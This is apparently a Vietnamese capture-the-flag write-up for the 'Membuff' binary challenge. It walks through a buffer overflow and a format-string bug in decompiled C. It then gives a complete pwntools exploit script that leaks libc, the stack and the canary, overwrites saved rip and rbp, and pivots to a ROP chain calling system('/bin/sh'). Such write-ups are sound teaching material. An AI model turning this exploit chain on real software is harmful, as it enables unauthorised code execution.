# Membuff
## Source:
```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int v4; // [rsp+8h] [rbp-128h] BYREF
  int v5; // [rsp+Ch] [rbp-124h] BYREF
  char s[200]; // [rsp+10h] [rbp-120h] BYREF
  char v7[50]; // [rsp+D8h] [rbp-58h] BYREF
  char v8[30]; // [rsp+10Ah] [rbp-26h] BYREF
  unsigned __int64 v9; // [rsp+128h] [rbp-8h]

  v9 = __readfsqword(0x28u);
  puts("welcome to membuff: ");
  puts("A challenge is a challenge");
  memset(v8, 0, sizeof(v8));
  memset(v7, 0, sizeof(v7));
  while ( 1 )
  {
    while ( 1 )
    {
      printf("> ");
      fflush(_bss_start);
      __isoc23_scanf("%u", &v5);
      if ( v5 != 3 )
        break;
      printf("which format ? > ");
      fflush(_bss_start);
      __isoc23_scanf("%u", &v4);
      puts("performing ... ");
      if ( v4 == 1 )
      {
        strcpy(v8, "{ \n \"buffer\": \"%s\" \n} \n");
      }
      else if ( v4 == 2 )
      {
        strcpy(v8, "%s\n");
      }
      else
      {
        puts("wrong format ! ");
      }
      puts("printing ... ");
      printf(v8, v7);
    }
    if ( v5 > 3 )
      break;
    if ( v5 == 1 )
    {
      memset(s, 0, 0xC7u);
      printf("read: ");
      fflush(_bss_start);
      read(0, s, 0xC7u);
    }
    else
    {
      if ( v5 != 2 )
        return 0;
      puts("performing ... ");
      strcpy(v7, s);
    }
  }
  return 0;
}
```
## Bug
Đây là một bài khá hay kết hợp giữa buffer overflow và format string đòi hỏi người giải phải vững kiến thức cũng như tỉnh táo khi xử lý
- Bài này cho chúng ta 3 option, đầu tiên là cho read vào biến `s` 199 byte,thứ 2 là nó sẽ strcpy từ s vào v7 và option thứ 3 nó sẽ cho ta chọn format để in v7 ra
- Bug của bài này khá dễ thấy ta có biến read vào `s` 199 byte rồi sau đó copy từ `s` qua `v7` tuy nhiên `v7` chỉ có 50 byte nên dữ liệu chắc chắn sẽ bị tràn xuống dưới

<img width="496" height="437" alt="image" src="https://github.com/user-attachments/assets/bf0e771c-fd0b-4f6e-94e5-7f3945feb736" />
<img width="726" height="127" alt="image" src="https://github.com/user-attachments/assets/1b6fe370-416c-447d-8064-4bfabca7b3ec" />

- Bug thứ 2 cần để ý hơn 1 tí, ở option 3 khi chọn format để in ra thì nếu ta không chọn 1 trong 2 format đó thì thay vì in ra `wrong format` và break thì nó chỉ in ra `wrong format` chứ không break mà vẫn tiếp tục printf.

<img width="507" height="206" alt="image" src="https://github.com/user-attachments/assets/41c37fe6-c873-4a40-bebe-de03e900d34f" />

- Điều này có nghĩa là chỉ cần ta tính toán và set up khi nhập vào thì ta có thể chọn format cho option 3 in ra luôn
## How to solve ?
Bài dùng vòng lặp nên ta có thể tận dụng những bug trên nhiều lần.Đầu tiên mình chỉ cần set up để cho nó leak libc,leak stack
### Tại sao lại cần leak stack ?
Hướng đi của mình trong bài này là stack pivot về ropchain của mình.Mà muốn stack pivot thì phải leak stack để tính saved rip,saved rbp cũng như target của mình nữa
- Đầu tiên mình dùng %p để leak stack và leak libc.Sau khi leak được libc thì mình sẽ tính ropchain và leave gadget và leak được stack thì mình sẽ tính saved rip cũng như saved rbp

<img width="698" height="42" alt="image" src="https://github.com/user-attachments/assets/b0dce8e5-9b5a-4693-889e-a8747452bd4b" />

<img width="375" height="146" alt="image" src="https://github.com/user-attachments/assets/b526c133-b5b2-43a2-9e95-1e8d1c5fe2bb" />

- Sau khi đã leak xong thì mình bắt đầu set up để stack pivot.Stack pivot thì đầu tiên mình phải thay saved rbp thành nơi mình muốn fake stack thành rồi sau đó thay saved rip thành leave ret gadget
### Set up saved rip 
- Đầu tiên mình tính toán thì thấy libc có sẵn tại saved rip sẽ lệch khoảng 2 đến 3 byte cuối so với leave gadget.Nên mình quyết định đổi 3 byte cuối của libc leak để nó thành leave gadget.Tuy nhiên mình không thể nhập một lúc 4 byte vì 4 byte thì set up khá dài nên khi strcpy xuống `v7` nó sẽ đè lun lên canary. Mình sẽ chia ra 2 lần nhập bằng fmstr 1 lần 2 byte và 1 lần là 1 byte 

<img width="400" height="79" alt="image" src="https://github.com/user-attachments/assets/610fa83d-8602-48e5-9bf0-92594b8f88b7" />

<img width="1172" height="395" alt="image" src="https://github.com/user-attachments/assets/714d334d-e0b9-462b-b50f-734b8fef509d" />

<img width="1237" height="320" alt="image" src="https://github.com/user-attachments/assets/40d7fcd7-adff-4971-b1f8-a8325134ab91" />

### Set up saved rbp
- Sau khi đã thay đổi saved rip thành leave gadget thì giờ chỉ cần thay đổi saved rbp thành target cụ thể là nơi mình định nhập ropchain vào thôi là xong.Và mình chọn biến `s` luôn cho tiện
- Với thao tác tương tự set up saved rip thì chỉ cần cắt byte từ cái mình muốn nhập và nhập vào thôi là xong

 <img width="1082" height="163" alt="image" src="https://github.com/user-attachments/assets/2f820d7d-2793-4549-ae9f-d825da87a461" />
 
- Đến đây chưa phải là xong vì mình còn chưa nhập ropchain và nếu mình nhập ropchain cùng lúc với set up saved rbp lun thì sẽ không được vì ropchain có chứa null nên nó sẽ end trước khi thay đổi saved rbp nên mình có thể nhập ropchain sau khi dã thay đổi cả saved rbp và saved rip rồi leave là xong

<img width="1304" height="252" alt="image" src="https://github.com/user-attachments/assets/e3843185-5c22-4529-b3d2-ea89c7c47cc9" />

# Solution
```c
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./chall_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False) 
context.terminal = ["cmd.exe", "/c", "start", "wt.exe", "wsl.exe", "bash", "-c"]

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript = '''

        c
        ''')

s  = lambda data               : p.send(data)
sl = lambda data               : p.sendline(data)
sa = lambda msg, data          : p.sendafter(msg, data)
sla= lambda msg, data          : p.sendlineafter(msg, data)
r  = lambda nbytes=4096        : p.recv(nbytes)
ru = lambda msg, drop=True     : p.recvuntil(msg, drop=drop)
rl = lambda                    : p.recvline()
ia = lambda                    : p.interactive()

if args.REMOTE:
    p = remote('127.0.0.1', 1337)
else:
    p = process(exe.path)
# GDB()
###       Leak libc,stack,canary,....       ####
sla(b'> ',b'1')
sa(b'read: ',b'a'*50+f'%45$p%43$p%44$p'.encode())
sla(b'> ',b'2')
sla(b'> ',b'3')
sla(b'which format ? > ',b'3')
ru(b'printing ... ')
rl()
libc_leak=int(r(14),16)
canary=int(r(18),16)
stack_leak=int(r(14),16)
print('stack leak:',hex(stack_leak))
saved_rip=stack_leak-0x98
rbp=saved_rip-8
print('saved rip:',hex(saved_rip))
print('canary:',hex(canary))
print('libc leak:',hex(libc_leak))
libc.address=libc_leak-0x2a1ca
print('libc base:',hex(libc.address))
pop_rdi=libc.address+0x000000000010f75b
binsh=next(libc.search(b'/bin/sh'))
system=libc.sym['system']
ret=libc.address+0x000000000002882f
onegadget=libc.address+0x583e3
leave=libc.address+0x00000000000299d2
print('leave:',hex(leave))

byte1=leave&0xffff
byte2=(leave>>16)&0xff
print(hex(byte1))
print(hex(byte2))
payload=p64(pop_rdi)+p64(binsh)+p64(ret)+p64(system)
###      Set up saved rip         ###
sla(b'> ',b'1')
sa(b'read: ',(b'a'*50+f'%{byte2}c%16$hhn'.encode()).ljust(64,b'b')+p64(saved_rip+2))
sla(b'> ',b'2')
sla(b'> ',b'3')
sla(b'which format ? > ',b'3')

sla(b'> ',b'1')
sa(b'read: ',(b'a'*50+f'%{byte1}c%17$hn'.encode()).ljust(72,b'b')+p64(saved_rip))
sla(b'> ',b'2')
sla(b'> ',b'3')
sla(b'which format ? > ',b'3')
target=saved_rip-0x128
print('target:',hex(target))
byte=target&0xffff
###       Set up saved rbp          ####
sla(b'> ',b'1')
sa(b'read: ',(b'a'*50+f'%{byte}c%17$hn'.encode()).ljust(72,b'a')+p64(rbp))
sla(b'> ',b'2')
sla(b'> ',b'3')
sla(b'which format ? > ',b'3')
###     Get shell       ####
sla(b'> ',b'1')
input()
sa(b'read: ',(b'a'*8+payload))
sla(b'> ',b'4')
ia()

```
## Cách giải khác 
- Chúng ta còn một vài cách khác nữa là nhập onegadget vô saved rip tuy nhiên không có onegadget nào thỏa mãn nên ta cũng phải set up cho nó thỏa mãn nên độ dài cũng ngang stack pivot nhưng stack pivot sẽ hay hơn nhiều
- Một cách khác nữa là  mình sẽ nhập ropchain bằng strcpy vô saved rip tuy nhiên cách này thì lại cực kỳ là chậm mỗi lần mình chỉ nhập được 1 lệnh vì ropchain sẽ có byte null và mình cũng phải set up để nhập lại canary vô nữa nên sẽ cực kì là tốn thời gian
